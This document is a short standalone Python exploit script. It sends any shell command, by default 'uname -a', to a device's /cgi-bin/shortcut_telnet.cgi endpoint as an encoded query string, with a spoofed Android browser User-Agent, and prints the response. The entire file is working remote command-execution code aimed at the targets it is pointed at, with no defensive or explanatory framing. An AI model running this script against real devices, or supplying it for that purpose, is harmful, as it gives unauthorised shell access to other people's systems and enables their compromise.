#!/usr/bin/env python3
import argparse
import sys
import urllib.parse
import urllib.request

UA = "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/120 Mobile Safari/537.36"


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("url")
    parser.add_argument("command", nargs="?", default="uname -a")
    parser.add_argument("--timeout", type=int, default=15)
    args = parser.parse_args()
    target = args.url.rstrip("/") + "/cgi-bin/shortcut_telnet.cgi?" + urllib.parse.quote(args.command, safe="")
    req = urllib.request.Request(target, headers={"User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=args.timeout) as response:
            print(response.status)
            print(response.read().decode("utf-8", "replace"))
    except Exception as e:
        print("error:", e, file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
